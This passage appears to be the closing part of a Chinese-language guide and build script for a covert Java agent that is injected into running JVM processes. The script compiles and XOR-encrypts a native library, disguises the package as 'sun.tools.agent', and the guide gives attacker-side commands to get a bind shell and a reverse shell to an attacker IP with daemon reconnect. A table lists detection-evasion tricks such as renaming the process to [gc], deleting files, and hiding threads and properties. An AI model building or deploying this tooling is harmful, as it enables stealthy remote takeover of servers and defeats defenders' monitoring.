        return 1
    fi
}

# ============================================
# 环境检查 — 编译阶段
# ============================================

check_build_env() {
    echo "=== 编译环境检查 ==="
    echo ""

    if command -v gcc &>/dev/null; then
        ok "gcc: $(gcc --version | head -1)"
    else
        fail "gcc 未安装"
        echo "    CentOS: yum install -y gcc"
        echo "    Ubuntu: apt install -y gcc"
        return 1
    fi

    if command -v python3 &>/dev/null; then
        ok "python3: $(python3 --version)"
    else
        fail "python3 未安装"
        echo "    CentOS: yum install -y python3"
        echo "    Ubuntu: apt install -y python3"
        return 1
    fi

    if command -v jar &>/dev/null; then
        ok "jar: $(jar --version 2>/dev/null || echo 'found')"
    else
        warn "jar 不在 PATH 中（将从 JDK 路径调用）"
    fi

    echo ""
    return 0
}

# ============================================
# 环境检查 — 目标运行阶段
# ============================================

check_target_env() {
    echo "=== 目标环境检查 ==="
    echo ""

    local target_pid="$1"
    local listen_port="${2:-39051}"

    if [ -z "$target_pid" ]; then
        echo "  当前 Java 进程列表:"
        echo ""
        local jps_bin
        jps_bin=$(which jps 2>/dev/null)
        if [ -n "$jps_bin" ]; then
            $jps_bin -l 2>/dev/null | while read line; do
                local pid_part=$(echo "$line" | awk '{print $1}')
                local name_part=$(echo "$line" | awk '{print $2}')
                local user_part=$(ps -o user= -p "$pid_part" 2>/dev/null)
                echo "    PID: $pid_part  用户: $user_part  应用: $name_part"
            done
        else
            ps aux | grep -E "java|tomcat|spring" | grep -v grep | while read line; do
                local pid_part=$(echo "$line" | awk '{print $2}')
                local user_part=$(echo "$line" | awk '{print $1}')
                local cmd_part=$(echo "$line" | awk '{for(i=11;i<=NF;i++) printf "%s ", $i; print ""}')
                echo "    PID: $pid_part  用户: $user_part  命令: $cmd_part"
            done
        fi
        echo ""
        echo "  用法: bash build.sh --check <PID> [端口]"
        echo "  例:   bash build.sh --check 12345 39051"
        return 0
    fi

    if [ ! -d "/proc/$target_pid" ]; then
        fail "PID $target_pid 不存在"
        return 1
    fi
    ok "PID $target_pid 存在"

    local proc_cmdline
    proc_cmdline=$(cat /proc/$target_pid/cmdline 2>/dev/null | tr '\0' ' ')
    if echo "$proc_cmdline" | grep -q "java\|tomcat\|spring"; then
        ok "是 Java 进程: $(echo "$proc_cmdline" | head -c 80)..."
    else
        fail "PID $target_pid 不是 Java 进程"
        warn "cmdline: $proc_cmdline"
        return 1
    fi

    local proc_user
    proc_user=$(ps -o user= -p "$target_pid" 2>/dev/null)
    local current_user
    current_user=$(whoami)
    if [ "$proc_user" = "$current_user" ]; then
        ok "用户匹配: $proc_user (当前: $current_user)"
    else
        warn "用户不匹配: 目标进程用户=$proc_user, 当前用户=$current_user"
        warn "attach 可能失败，需要切换到 $proc_user 用户执行"
    fi

    local target_java_version=""
    local target_java_home
    target_java_home=$(cat /proc/$target_pid/environ 2>/dev/null | tr '\0' '\n' | grep "^JAVA_HOME=" | cut -d= -f2)
    if [ -n "$target_java_home" ] && [ -x "$target_java_home/bin/java" ]; then
        target_java_version=$($target_java_home/bin/java -version 2>&1 | head -1 | awk -F '"' '{print $2}')
    fi

    if [ -z "$target_java_version" ]; then
        local target_java_bin
        target_java_bin=$(echo "$proc_cmdline" | awk '{print $1}')
        if [ -x "$target_java_bin" ]; then
            target_java_version=$($target_java_bin -version 2>&1 | head -1 | awk -F '"' '{print $2}')
        fi
    fi

    if [ -z "$target_java_version" ]; then
        local jcmd_bin
        jcmd_bin=$(which jcmd 2>/dev/null)
        if [ -n "$jcmd_bin" ]; then
            target_java_version=$($jcmd_bin "$target_pid" VM.version 2>/dev/null | grep "Java HotSpot\|OpenJDK" | head -1)
        fi
    fi

    if [ -n "$target_java_version" ]; then
        ok "目标 JDK 版本: $target_java_version"
        if echo "$target_java_version" | grep -q "1\.8\."; then
            ok "目标 JDK 是 Java 8 — 版本匹配"
        else
            warn "目标 JDK 不是 Java 8 ($target_java_version)"
            warn "Agent 用 Java 8 编译，可能需要降级 target 或用目标 JDK 重新编译"
        fi
    else
        warn "无法检测目标 JDK 版本（不影响注入，但建议确认版本兼容性）"
    fi

    if command -v ss &>/dev/null; then
        if ss -tlnp | grep -q ":$listen_port "; then
            fail "端口 $listen_port 已被占用:"
            ss -tlnp | grep ":$listen_port "
            warn "请使用其他端口: bash build.sh --check <PID> <其他端口>"
            return 1
        else
            ok "端口 $listen_port 可用"
        fi
    elif command -v netstat &>/dev/null; then
        if netstat -tlnp | grep -q ":$listen_port "; then
            fail "端口 $listen_port 已被占用"
            netstat -tlnp | grep ":$listen_port "
            return 1
        else
            ok "端口 $listen_port 可用"
        fi
    else
        warn "无法检查端口占用（缺少 ss 和 netstat）"
    fi

    if [ -r "/proc/$target_pid/maps" ]; then
        ok "/proc/$target_pid 可读"
    else
        warn "/proc/$target_pid/maps 不可读 — 可能影响诊断"
    fi

    if [ -w "/proc/$target_pid" ]; then
        ok "有 attach 权限"
    else
        warn "可能没有 attach 权限（需要 root 或同用户）"
    fi

    local target_cmdline_lower
    target_cmdline_lower=$(echo "$proc_cmdline" | tr 'A-Z' 'a-z')
    if echo "$target_cmdline_lower" | grep -q "javaagent\|agentmain"; then
        warn "目标进程已有 javaagent 参数"
    fi

    if echo "$proc_cmdline" | grep -q "java.security.manager"; then
        warn "目标 JVM 启用了 SecurityManager — agent 可能被限制"
    else
        ok "目标 JVM 未启用 SecurityManager"
    fi

    echo ""
    echo "=== 检查完成 ==="
    echo ""

    return 0
}

# ============================================
# 主流程
# ============================================

MODE="build"
TARGET_PID=""
LISTEN_PORT="39051"

while [[ $# -gt 0 ]]; do
    case "$1" in
        --check)
            MODE="check"
            TARGET_PID="$2"
            LISTEN_PORT="${3:-39051}"
            shift 3
            ;;
        --build)
            MODE="build"
            shift
            ;;
        *)
            shift
            ;;
    esac
done

if ! check_build_env; then
    exit 1
fi

if [ "$MODE" = "check" ] && [ -z "$TARGET_PID" ]; then
    check_target_env
    exit 0
fi

if [ "$MODE" = "check" ] && [ -n "$TARGET_PID" ]; then
    check_target_env "$TARGET_PID" "$LISTEN_PORT"
    exit 0
fi

echo "=== JDK 8 检测 ==="
JAVA8=$(detect_jdk8)

if [ -z "$JAVA8" ]; then
    JAVA8=$(download_jdk8)
    if [ -z "$JAVA8" ]; then
        exit 1
    fi
fi

ok "JDK 8: $JAVA8"

JAVAC="$JAVA8/bin/javac"
JAVA_BIN="$JAVA8/bin/java"

if [ ! -x "$JAVAC" ]; then
    fail "缺少 javac"
    exit 1
fi

echo ""

WORKDIR=$(dirname "$(readlink -f "$0")")
cd "$WORKDIR"

echo "=== 编译 ==="
echo ""

echo "[1/7] 编译 C 原生库..."
gcc -shared -fPIC -o libbridge.so native_bridge.c \
    -I${JAVA8}/include -I${JAVA8}/include/linux
ok "libbridge.so"

echo "[2/7] 加密原生库..."
mkdir -p resources
python3 -c "
data = open('libbridge.so','rb').read()
key = b'\x4E\x49\x45\x4E\x49'
enc = bytes(b ^ key[i%len(key)] for i,b in enumerate(data))
open('resources/libbridge.enc','wb').write(enc)
print(f'      -> resources/libbridge.enc ({len(enc)} bytes)')
"

echo "[3/7] 创建包目录..."
mkdir -p sun/tools/agent

echo "[4/7] 编译 Agent 类..."
${JAVAC} -cp ${JAVA8}/lib/tools.jar \
    sun/tools/agent/AgentMain.java \
    sun/tools/agent/NativeBridge.java \
    sun/tools/agent/NativeLoader.java
ok "Agent 类编译完成"

echo "[5/7] 编译 Attach 工具..."
${JAVAC} -cp ${JAVA8}/lib/tools.jar Attach.java
ok "Attach 编译完成"

echo "[6/7] 编译测试靶机..."
${JAVAC} DummyApp.java
ok "DummyApp 编译完成"

echo "[7/7] 打包 fat-jar..."
cat > MANIFEST.MF << 'EOF'
Premain-Class: sun.tools.agent.AgentMain
Agent-Class: sun.tools.agent.AgentMain
Can-Redefine-Classes: true
Can-Retransform-Classes: true

EOF
jar cfm agent.jar MANIFEST.MF \
    sun/tools/agent/*.class \
    resources/libbridge.enc
ok "agent.jar 打包完成"

echo ""
echo "=========================================="
echo "  编译完成"
echo "=========================================="
echo ""
echo "  agent.jar: $(pwd)/agent.jar"
echo "  JAVA8:     $JAVA8"
echo ""
echo "--- 使用方式 ---"
echo ""
echo "  1. 环境检查 (列出 Java 进程):"
echo "     bash build.sh --check"
echo ""
echo "  2. 环境检查 (指定目标 PID):"
echo "     bash build.sh --check <PID> [端口]"
echo ""
echo "  3. 启动靶机:"
echo "     $JAVA_BIN DummyApp &"
echo ""
echo "  4. 注入 (仅 bind shell):"
echo "     $JAVA_BIN -cp $JAVA8/lib/tools.jar:. Attach <PID> agent.jar"
echo ""
echo "  5. 注入 (仅反弹 shell):"
echo "     $JAVA_BIN -cp $JAVA8/lib/tools.jar:. Attach <PID> agent.jar reverse.host=<IP>,reverse.port=4444"
echo ""
echo "  6. 注入 (bind + 反弹 + 守护重连):"
echo "     $JAVA_BIN -cp $JAVA8/lib/tools.jar:. Attach <PID> agent.jar port=39051,reverse.host=<IP>,reverse.port=4444,reverse.daemon=1"
echo ""
echo "  7. Bind shell 测试:"
echo "     python3 client.py 127.0.0.1 39051 \"id\""
echo ""
echo "  8. 反弹 shell 监听:"
echo "     python3 listener.py 4444"
echo ""
echo "  9. 验证隐蔽性:"
echo "     ls -la agent.jar"
echo "     ps aux | grep gc"
echo "     ss -tlnp | grep 39051"
echo ""
echo "  10. 清理:"
echo "      kill <PID>; pkill -f gc"
echo ""
```

---

## 11. 使用方式

### 场景一：纯编译

```bash
bash build.sh
```

### 场景二：列出当前 Java 进程

```bash
bash build.sh --check
```

### 场景三：检查特定目标进程

```bash
bash build.sh --check 12345 39051
```

### 场景四：仅 Bind Shell

```bash
# 攻击者侧
python3 client.py <目标IP> 39051 "id"
```

### 场景五：仅反弹 Shell

```bash
# 攻击者侧 — 开监听
python3 listener.py 4444

# 目标机 — 注入，指定反弹目标
$JAVA8/bin/java -cp $JAVA8/lib/tools.jar:. Attach <PID> agent.jar reverse.host=<攻击者IP>,reverse.port=4444
```

### 场景六：Bind + 反弹 Shell

```bash
# 攻击者侧
python3 listener.py 4444 &

# 目标机
$JAVA8/bin/java -cp $JAVA8/lib/tools.jar:. Attach <PID> agent.jar port=39051,reverse.host=<攻击者IP>,reverse.port=4444
```

### 场景七：守护重连

```bash
$JAVA8/bin/java -cp $JAVA8/lib/tools.jar:. Attach <PID> agent.jar reverse.host=<攻击者IP>,reverse.port=4444,reverse.daemon=1
```

### 场景八：完整流程

```bash
# 1. 编译
bash build.sh

# 2. 列出 Java 进程
bash build.sh --check

# 3. 检查目标
bash build.sh --check 12345 39051

# 4. 攻击者侧开监听
python3 listener.py 4444

# 5. 注入
$JAVA8/bin/java -cp $JAVA8/lib/tools.jar:. Attach 12345 agent.jar port=39051,reverse.host=<IP>,reverse.port=4444

# 6. 测试 bind shell
python3 client.py 127.0.0.1 39051 "id"

# 7. 验证隐蔽性
ls -la agent.jar
ps aux | grep gc
ss -tlnp | grep 39051
jcmd 12345 VM.system_properties | grep -E "agent|reverse"
```

---

## 12. 隐蔽性对照表

| 检测面 | 绕过方式 |
|---|---|
| Java Runtime.exec() | bind + reverse 都走 native 层 popen / fork+exec |
| Java ProcessBuilder | 不使用 ProcessBuilder |
| jar 文件落地 | Attach 层 + Agent 层双重删除 |
| Instrumentation transformer | 全字段名清理 + 父类递归 |
| ClassLoader classes 列表 | 遍历 ClassLoader 链清除 |
| 线程名 | 17 个 JDK 线程名随机选取 |
| 线程 tid | 设为 0 |
| 原生库文件名 | 13 个 JDK 库名随机选取 |
| 原生库路径 | 4 个候选路径依次尝试 |
| 系统属性 | 注入后清除（含 reverse.* 参数） |
| native comm 名 | prctl 改为 [gc] |
| native cmdline | /proc/self/stat arg_start 覆写为 [gc] |
| 反弹 shell 进程名 | disguise_process + execl 替换进程映像 |
| 反弹 shell 父进程 | setsid 脱离终端，ppid=1 |
| 监听端口 | 可通过参数指定 |
| 原生库落地窗口 | 加载后立即删除 |

---

## 13. 环境检查覆盖项

| 检查项 | 说明 | 失败处理 |
|---|---|---|
| gcc | 编译 C 原生库 | 提示安装命令 |
| python3 | 加密原生库 | 提示安装命令 |
| JDK 8 (jni.h + tools.jar) | 编译 Java 类 | 自动下载或提示安装 |
| PID 有效性 | 目标进程是否存在 | 终止 |
| Java 进程验证 | cmdline 包含 java | 终止 |
| 用户匹配 | attach 需要同用户 | 警告 |
| JDK 版本 | Agent Java 8 vs 目标版本 | 警告版本不匹配 |
| 端口占用 | 39051 是否空闲 | 终止或提示换端口 |
| /proc 可读 | 内存映射访问 | 警告 |
| attach 权限 | /proc/PID 写权限 | 警告 |
| SecurityManager | 目标 JVM 安全管理器 | 警告 |
| 已有 agent | javaagent 参数 | 警告 |
